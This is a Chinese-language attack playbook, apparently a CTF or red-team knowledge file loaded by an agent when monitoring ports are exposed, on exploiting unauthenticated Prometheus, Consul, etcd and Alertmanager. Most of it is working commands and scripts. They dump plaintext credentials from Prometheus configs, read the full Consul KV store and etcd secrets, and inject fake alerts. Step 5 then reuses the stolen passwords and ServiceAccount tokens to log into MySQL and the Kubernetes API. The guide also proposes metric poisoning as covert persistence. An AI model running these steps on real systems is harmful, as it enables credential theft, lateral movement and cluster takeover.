---
title: Prometheus/Consul/etcd 运维面：配置明文、KV 全量读取与集群凭据链
categories: ["web"]
topics: ["Prometheus status/config", "/-/reload 与 /-/quit", "Consul KV 未授权", "etcd v3 range 直读", "Alertmanager 告警注入", "node_exporter 信息面"]
signals: ["9090 /graph 与 /api/v1/targets", "8500 /v1/agent/self", "2379 /v3/kv/range", "9093 /api/v2/alerts", "9100 /metrics", "cadvisor /containers"]
load_when: 目标暴露 9090/8500/2379/9093/9100 等运维端口，或响应含 Prometheus/Consul/etcd 特征时加载
---

# Prometheus/Consul/etcd 运维面：配置明文、KV 全量读取与集群凭据链

> **适用版本**：Prometheus 2.x；Consul 1.x–1.20；etcd 3.3–3.5；Alertmanager 0.2x；node_exporter 1.x；cAdvisor 0.4x
> **最后更新**：2026-12-06
> **覆盖**：Prometheus 管理 API 与配置明文、Consul 无 ACL 的 KV/Catalog、etcd v3 gRPC-gateway 直读、Alertmanager 注入、exporter 信息面、从这些服务捞 K8s/DB 凭据的链路
> **参考**：见文末「参考来源」；与 `web-kubernetes-api-unauthed.md` 的边界：那边讲 6443 与 SA Token，这里讲运维组件的 HTTP 面

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

这套组件的共同点：**默认没有认证**，只需要网络可达。判型靠响应体特征，不靠端口（端口可改）。

第一信号：
1. Prometheus：`GET /` 返回 `Prometheus` UI，`/-/healthy` 回 `Prometheus Server is Healthy.`；`/api/v1/status/buildinfo` 给出 `version`。
2. Consul：`/v1/status/leader` 回 `"10.0.0.5:8300"`；`/ui/` 是可交互控制台。
3. etcd：`/version` 回 `{"etcdserver":"3.5.x","etcdcluster":"3.5.0"}`；`/health` 回 `{"health":"true"}`。
4. Alertmanager：`/api/v2/status` 回 JSON 含 `cluster`、`versionInfo`。
5. exporter 类：`/metrics` 回 `# HELP go_...`，其中 `node_exporter_build_info` / `container_...` 暴露主机与容器名。

```bash
T=10.0.0.10
for p in 9090 9093 8500 8600 2379 2380 9100 8080 3000; do timeout 2 bash -c "echo >/dev/tcp/$T/$p" 2>/dev/null && echo "[+] $p"; done
curl -s "http://$T:9090/-/healthy"; curl -s "http://$T:9090/api/v1/status/buildinfo"
curl -s "http://$T:9090/api/v1/targets?state=active" | head -c 400
curl -s "http://$T:9090/api/v1/status/config" | head -c 600
curl -s "http://$T:8500/v1/status/leader"; curl -s "http://$T:8500/v1/agent/self" | head -c 400
curl -s "http://$T:2379/version"; curl -s "http://$T:2379/v3/maintenance/status" -X POST -d '{}'
```

| 现象 | 推断 |
| --- | --- |
| `/api/v1/status/config` 回 200 且 body 是 YAML | 配置全明文外泄，`basic_auth`/`bearer_token`/`remote_write` 里的凭据可直接用 |
| `/api/v1/targets` 列出大量 `instance:port` | 内网资产表到手，job 名还告诉你每台机器角色（kubelet、mysql、redis） |
| `/-/reload` 回 405 或 `Lifecycle API is not enabled` | 未开 `--web.enable-lifecycle`，别在这一步纠缠 |
| `/v1/kv/?recurse` 回 `[]` 或 403 | 前者是空 KV 或 ACL 拦，后者是 ACL 启用；用 `/v1/agent/self` 区分 |
| `/v1/agent/self` 含 `"ACLs":"disabled"`/无 `acl` 段 | ACL 未启用，KV/Catalog 全开 |
| `/v3/kv/range` POST 回 `{"kvs":[...]}` | etcd 未授权，**整个集群的 Secret 都可解** |
| `/api/v2/alerts` 可 POST | 可注入假告警，触发 receiver webhook（内网 SSRF/钓鱼面） |

## 核心知识点

### 1. Prometheus：管理 API 的三层门槛

| 端点 | 方法 | 默认可用 | 前置 |
| --- | --- | --- | --- |
| `/-/healthy`、`/-/ready` | GET | ✅ 恒 200 | 无（探活，不代表有数据） |
| `/api/v1/query`、`/api/v1/targets`、`/api/v1/status/config` | GET | ✅ | 无 |
| `/-/reload`、`/-/quit` | **PUT/POST** | ❌ | `--web.enable-lifecycle` |
| `/api/v1/admin/tsdb/delete_series`、`/snapshot` | POST | ❌ | `--web.enable-admin-api` |
| `/api/v1/write`（remote write 接收） | POST | ❌ | `--web.enable-remote-write-receiver` |

两个最常见的误判：**用 GET 打 `/-/reload` 得 405 就以为没开**（它只认 PUT/POST）；**`/-/healthy` 回 200 就以为服务"可用"**（它恒 200，哪怕配置全错）。

`/api/v1/status/config` 返回的是**运行中的完整 YAML**，这是本组件的核心价值：

```yaml
scrape_configs:
- job_name: mysql
  basic_auth: {username: exporter, password: S3cr3t}
  static_configs: [{targets: ['10.0.0.21:9104']}]
remote_write:
- url: https://victoria:8428/api/v1/write
  authorization: {credentials: Bearer eyJhbGciOi...}
```

### 2. Prometheus 的资产测绘价值：targets + labels

`/api/v1/targets?state=active` 每个元素含 `scrapeUrl`、`labels`（`job`、`instance`、`namespace`、`pod`），`/api/v1/label/<name>/values` 能枚举所有 label 值。一旦 Prometheus 抓了 kubelet/cadvisor，`namespace`/`pod` label 就等于把整集群的 Pod 列表交出来；抓到 `blackbox_exporter` 的 `probe_success` 等于内网存活表。`/graph` 只是 UI，真正要的是它背后的 `/api/v1/query?query=<PromQL>`——**任意 PromQL** 意味着能读任何一个指标，包括某些 exporter 误暴露的 `password`、`token` 标签。

### 3. Consul：ACL 未启用时 `/v1/kv` 就是配置中心裸奔

Consul 的 HTTP API 在 8500，ACL 是"可选开启"的：新版本默认 `acl.default_policy = "allow"`（等价于不鉴权）。四个高价值端点：

- `GET /v1/kv/?recurse`：整棵 KV 树，键名常是 `service/<name>/config`、`vault/...`、`db/password`。
- `GET /v1/agent/self`：本机 agent 全量配置，含 `Config.Datacenter`、`NodeName`、`Server`、`Ports`；**ACL 未启用时会回显 `encrypt`（gossip 加密密钥）**（需实测具体版本是否仍回显）。
- `GET /v1/catalog/services` → `GET /v1/catalog/service/<name>`：全集群服务与它们注册的地址/端口，等价于内网资产表。
- `GET /v1/agent/members`：所有节点（含 server），可判拓扑。

`/v1/acl/list` 在 ACL 未启用时也能读（返回空或默认 token），`/v1/agent/self` 的 `Stats` 段还有 `consul.runtime.*` 运行信息。

### 4. etcd v3：gRPC-gateway 让 HTTP 也能读全量

etcd 3.x 在 2379 上同时开 gRPC 与 **gRPC-gateway（HTTP/JSON）**，路径前缀 `/v3/`。key/value 都是 **base64**，`range_end` 用 `\x00` 的 base64（`AA==`）表示"到末尾"，所以"取全部"就是：

```bash
curl -s http://$T:2379/v3/kv/range -X POST -d '{"key":"AA==","range_end":"AA=="}'
# key=AA== 即 "\x00"，按下限/上限包住整个键空间
```

拿到 `{"kvs":[{"key":"L3JlZ2lzdHJ5L3BvZHMv...","value":"eyJhcGlWZXJzaW9u...","version":"17"}]}` 后 base64 解码即是 `/registry/pods/...`、`/registry/secrets/...` 的 protobuf/JSON。`/v3/maintenance/status` 给 `dbSize`、`leader`、`raftIndex`；`/v3/maintenance/defrag`、`/v3/cluster/member/list` 都是未授权可达（前提：etcd 未开 `--client-cert-auth` 且无 auth）。`etcdctl --endpoints=$T:2379 get --prefix / --keys-only` 更省事。

### 5. Alertmanager：能读告警，还能"写"告警

`/api/v2/alerts`（GET 列当前告警、**POST 注入新告警**）、`/api/v2/silences`、`/api/v2/status`。注入的告警会按路由匹配进入 receiver（webhook/邮件/钉钉），因此它可以当 **内网 SSRF 触发器**，也可以用来发钓鱼消息。`/api/v2/status` 的 `config` 字段里常带 webhook URL 与其 `http_config.basic_auth`。

### 6. exporter 的信息面

- `node_exporter`（9100）：`/metrics` 含 `node_uname_info`（内核/主机名）、`node_filesystem_*`、`node_systemd_unit_state`（装了哪些服务）。**`--collector.textfile.directory`** 下若有人在跑的脚本里写密钥，会被暴露成指标。
- `cAdvisor`（8080）：`/metrics` 带 `container_label_*`（含 Pod 名/namespace），`/containers/` 是 HTML 列表；容器 `image` 与 `name` 直接暴露业务栈。
- 二者都**没有认证**，只要端口可达。

### 7. 从运维面到 Kubernetes/数据库的凭据链（同一条链，三种入口）

```
Prometheus /api/v1/status/config ─┬─ basic_auth 密码 ──→ exporter(9104/9187/9121) ──→ MySQL/PG/Redis
                                  ├─ remote_write bearer ──→ 长期存储（VictoriaMetrics）
                                  └─ scrape target 列表 ──→ 内网资产表
Consul /v1/kv ────────────────────┼─ db/password、vault token、k8s kubeconfig
                                  └─ service 注册表 ──→ 端口/地址
etcd /v3/kv/range ────────────────┴─ /registry/secrets/* ──→ ServiceAccount token ──→ 集群 API 6443
```

三条路的终点常常是同一张"内网凭据表"，区别只在于谁先被读到。

## 攻击链与解题流程

### Step 1 判型与版本

**目的**：确认是 Prometheus/Consul/etcd 中的哪一个，并拿到精确版本（决定 API 路径与可用端点）。

**命令**：

```bash
curl -s "http://$T:9090/api/v1/status/buildinfo"; curl -s "http://$T:8500/v1/status/leader"
curl -s "http://$T:2379/version"; curl -s "http://$T:2379/v3/maintenance/status" -X POST -d '{}'
```

**失败分支**：
- 9090 回 HTML 但 `/api/v1/*` 404：可能是 Grafana 或反代了别的服务，看 `<title>`。
- 2379 回 `http: server gave HTTP response to HTTPS client`：该 etcd 只开 TLS，用 `https://` 再试。
- 8500 回 403：ACL 已启用，转 Step 4 找 token。

### Step 2 抽配置与资产表

**目的**：一次拿到内网资产清单与明文凭据。

**命令**：

```bash
curl -s "http://$T:9090/api/v1/status/config" -o /tmp/prom.yml; grep -nE 'password|token|credentials|username|targets' /tmp/prom.yml | head -30
curl -s "http://$T:9090/api/v1/targets?state=active" | python3 -c '
import sys,json
for t in json.load(sys.stdin)["data"]["activeTargets"]:
    lb=t["labels"]; print(t["scrapeUrl"], "|", lb.get("job"), "|", lb.get("namespace","-"))'
```

**失败分支**：
- 配置里 `password: <secret>` 被脱敏（少数发行版会）：改从 targets + `/api/v1/query` 找 `*_build_info` 与 `up` 指标反推。
- targets 为空：Prometheus 只做 remote write 接收，转向 `/api/v1/query?query=up` 看历史目标。

### Step 3 用标签补齐集群信息

**目的**：把 targets 变成"服务→Pod→namespace"的映射，为打 kubelet/etcd 做准备。

**命令**：

```bash
curl -s "http://$T:9090/api/v1/label/__name__/values" | head -c 300
curl -s "http://$T:9090/api/v1/query?query=count%20by%20(namespace)%20(kube_pod_info)"
curl -s "http://$T:9090/api/v1/query?query=up%3D%3D0"     # 挂掉的目标也是目标
```

**失败分支**：
- `query` 回 `bad_data`：PromQL 未 URL 编码，用 `--data-urlencode 'query=...'`。
- 无 kube_* 指标：集群没接 kube-state-metrics，只能靠 targets 的 `instance`。

### Step 4 读 Consul KV 与 etcd 全量

**目的**：从配置中心直取数据库口令、kubeconfig、SA token。

**命令**：

```bash
curl -s "http://$T:8500/v1/kv/?recurse" | python3 -c '
import sys,json,base64
for kv in json.load(sys.stdin): print(kv["Key"], "=", base64.b64decode(kv["Value"] or "").decode(errors="replace"))'
curl -s "http://$T:8500/v1/catalog/services" ; curl -s "http://$T:8500/v1/catalog/datacenter/default/services/mysql"
curl -s http://$T:2379/v3/kv/range -X POST -d '{"key":"AA==","range_end":"AA=="}' \
 | python3 -c 'import sys,json,base64
for kv in json.load(sys.stdin).get("kvs",[]): print(base64.b64decode(kv["key"]).decode(errors="replace"))' | head -30
```

**失败分支**：
- Consul KV 空但 catalog 有服务：KV 存在别的 datacenter，加 `?dc=`。
- etcd 回 `{"error":"etcdserver: user name is empty"}`：开了 auth，需要 `Authorization: <token>`（先试默认 `root:` 空密码）。
- etcd 回 404：老版本走 v2 API `/v2/keys/?recursive=true`。

### Step 5 从凭据到下一跳

**目的**：把读到的口令/token 用到实际服务上，形成横向。

**命令**：

```bash
# 1) exporter 口令 → 直连数据库
mysql -h 10.0.0.21 -u exporter -p'S3cr3t' -e 'show databases;'
# 2) etcd 里的 SA token → 集群 API
TOKEN=$(base64 -d <<< "$(curl -s http://$T:2379/v3/kv/range -X POST -d '{"key":"L3JlZ2lzdHJ5L3NlY3JldHMvZGVmYXVsdC90b2tlbi0='}' | python3 -c 'import sys,json;print(json.load(sys.stdin)["kvs"][0]["value"])')" | tr -d '\0')
# 3) 用 token 列出 pod
kubectl --server=https://10.0.0.1:6443 --token="$TOKEN" --insecure-skip-tls-verify get pods -A
```

**失败分支**：
- DB 拒连（`Host not allowed`）：口令只能从 exporter 本机用，先拿 exporter 的 SSRF/或别的跳板。
- token 已过期（`Unauthorized`）：etcd 里的 Secret 是历史值，找 `version` 更大的 key。
- 6443 不可达：回到 `web-kubernetes-api-unauthed.md` 的 kubelet 10250 路线。

### Step 6 Alertmanager 注入与收尾

**目的**：把告警面当 SSRF/钓鱼触发器，或至少拿到 receiver 的凭据。

**命令**：

```bash
curl -s "http://$T:9093/api/v2/status" | python3 -m json.tool | grep -iE 'webhook|url|password' | head
curl -s -X POST "http://$T:9093/api/v2/alerts" -H 'Content-Type: application/json' -d '[{
 "labels":{"alertname":"CTFProbe","severity":"critical"},
 "annotations":{"summary":"test"}}]'
curl -s "http://$T:9093/api/v2/alerts" | head -c 300
```

**失败分支**：
- POST 回 400：`startsAt` 缺失或 label 不匹配路由，补 `"startsAt":"2026-12-06T00:00:00Z"`。
- 注入成功但无外连：receiver 是邮件/IM，只在 CTF 里作为"制造噪音"用，别指望回连。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| lifecycle 端点只认 PUT/POST | 开 `--web.enable-lifecycle` | `curl -X POST /-/reload`，GET 恒 405 |
| `/-/quit` 直接关进程 | 同上 | 慎用：CTF 会毁掉唯一入口，先备份证据 |
| admin API 快照 | 开 `--web.enable-admin-api` | `POST /api/v1/admin/tsdb/snapshot` 落盘后借 LFI 取 |
| remote write 面 | 开 `--web.enable-remote-write-receiver` | 可伪造指标污染监控（隐蔽持久化） |
| Consul ACL 只读 token | ACL 启用但给了匿名读 | `/v1/kv` 403 但 `/v1/catalog` 200，先枚举服务再要 KV |
| Consul 多 datacenter | 单 agent 只看到本 dc | 遍历 `/v1/catalog/datacenters` |
| etcd v2 回退 | 3.5 之前也开 v2 | `/v2/keys/?recursive=true` 结构更友好 |
| etcd TLS-only | 2379 拒 HTTP | 用 `https://` + `--insecure-skip-tls-verify`（etcdctl） |
| Prometheus 反代子路径 | 前面有 nginx 加前缀 | `/prometheus/api/v1/...`，先看 HTML 里的 `pathPrefix` |

## 工具与脚本模板

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| curl | ≥7.68 | 所有 HTTP 端点探测 | etcd 用 `-X POST -d '{}'` |
| etcdctl | 3.5.x | `get --prefix /` 直读 | `--endpoints` + `ETCDCTL_API=3` |
| consul | 1.x | `consul kv export` 全量导出 | 同样只需 HTTP 可达 |
| jq / python3 | 任意 | 解 base64、遍历 JSON | Prometheus 响应嵌套深，用 python 更省事 |
| promtool | 2.x | 校验/格式化抓到的 prom.yml | 也用于离线复现配置 |

**脚本 1：Prometheus + Consul + etcd 只读巡检**

```python
#!/usr/bin/env python3
"""运维三件套只读巡检：python3 ops_recon.py 10.0.0.10"""
import sys, json, base64, urllib3, requests
urllib3.disable_warnings(); H = sys.argv[1]; S = requests.Session(); S.verify = False; S.timeout = 6

def get(url, **kw):
    try: return S.get(url, **kw)
    except Exception as e: return None

p = get(f"http://{H}:9090/api/v1/status/buildinfo")
if p and p.ok: print("[+] Prometheus", p.json()["data"]["version"])
cfg = get(f"http://{H}:9090/api/v1/status/config")
if cfg and cfg.ok:
    open("/tmp/prom.yml", "w").write(cfg.json()["data"]["yaml"])
    print("[+] 配置已存 /tmp/prom.yml")
tg = get(f"http://{H}:9090/api/v1/targets?state=active")
if tg and tg.ok:
    for t in tg.json()["data"]["activeTargets"][:30]:
        print("   target", t["scrapeUrl"], t["labels"].get("job"))

c = get(f"http://{H}:8500/v1/kv/?recurse")
if c and c.ok and c.text.strip().startswith("["):
    for kv in c.json()[:30]:
        val = base64.b64decode(kv["Value"] or "").decode("utf-8", "replace")
        print("   consul", kv["Key"], "=", val[:80])

e = S.post(f"http://{H}:2379/v3/kv/range", json={"key": "AA==", "range_end": "AA=="})
if e.ok and "kvs" in e.text:
    for kv in e.json().get("kvs", [])[:20]:
        print("   etcd", base64.b64decode(kv["key"]).decode("utf-8", "replace"), "v" + kv.get("version", "?"))
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 用 GET 打 `/-/reload` | 405，误判"未开 lifecycle" | 改 `-X POST`/`-X PUT` 再试 |
| 拿 `/-/healthy` 200 当"可打" | 后续 API 全 404 | 再看 `/api/v1/status/buildinfo` |
| `/-/quit` 提前执行 | 服务被关，后续全断 | 先取配置/targets，最后再做破坏性操作 |
| etcd `range` 不写 `range_end` | 只回到一个 key | 必须带 `"range_end":"AA=="` 取全量 |
| 忽略 base64 | 输出乱码当"加密" | `base64 -d`/python `b64decode` 后再看 |
| etcd 走 v3 打老集群 | 404 | 3.0/3.1 只开 v2：`/v2/keys/?recursive=true` |
| Consul 403 就放弃 | 误判"全关" | 分别看 `/v1/catalog/services` 与 `/v1/status/leader` |
| 把 `acl_datacenter` 当开关 | 配置字段存在≠ACL 生效 | 看 `/v1/agent/self` 的 `ACLs`/实际 403 |
| PromQL 未编码 | `bad_data` | 用 `--data-urlencode` 或 requests 的 `params` |
| Alertmanager 注入缺 `startsAt` | 400 | 补 RFC3339 时间戳再 POST |

## 进阶方向

- **PromQL 当数据库查**：`count by (__name__)`、`{__name__=~".*password.*"}` 这类查询能在指标层捞出误配的敏感 label，比读配置更快。
- **指标投毒做隐蔽持久化**：开了 remote-write receiver 时可写假 `up=0` 触发误告警，或用同名 metric 覆盖真实值，属于红队视角的"监控层后门"。
- **Consul 到 Vault 的桥**：Consul KV 里常见 `vault/` 前缀与 Vault token，读到即打通动态凭据系统，收益远大于单库口令。
- **etcd 的 Secret 解包**：`/registry/secrets/<ns>/<name>` 的 value 是 protobuf 包着的 base64，用 `kubectl get secret -o yaml` 同构解析，可批量拿 SA token。

## 参考来源

1. Prometheus 官方文档：Management API（`/-/reload`、`/-/quit` 只接受 PUT/POST 且需 `--web.enable-lifecycle`） — https://prometheus.io/docs/prometheus/latest/management_api/ （访问于 2026-12-06）
2. Prometheus 官方文档：Security model（明确默认无认证、需前置反代/`--web.config.file`） — https://prometheus.io/docs/operating/security/ （访问于 2026-12-06）
3. HashiCorp Consul API 文档：KV Store（`/v1/kv/?recurse`） — https://developer.hashicorp.com/consul/api-docs/kv （访问于 2026-12-06）
4. HashiCorp Consul API 文档：Agent（`/v1/agent/self` 与 `Config` 字段） — https://developer.hashicorp.com/consul/api-docs/agent （访问于 2026-12-06）
5. etcd 官方文档：gRPC gateway（`/v3/kv/range`、`/v3/maintenance/status` 的 HTTP/JSON 映射与 base64 约定） — https://etcd.io/docs/v3.5/dev-guide/api_grpc_gateway/ （访问于 2026-12-06）
6. etcd 官方文档：Transport security model（未开 `--client-cert-auth` 即明文）+ 认证 — https://etcd.io/docs/v3.5/op-guide/security/ （访问于 2026-12-06）
7. Prometheus Alertmanager 文档：HTTP API v2（`/api/v2/alerts` 的 GET/POST 语义） — https://prometheus.io/docs/alerting/latest/clients/ （访问于 2026-12-06）
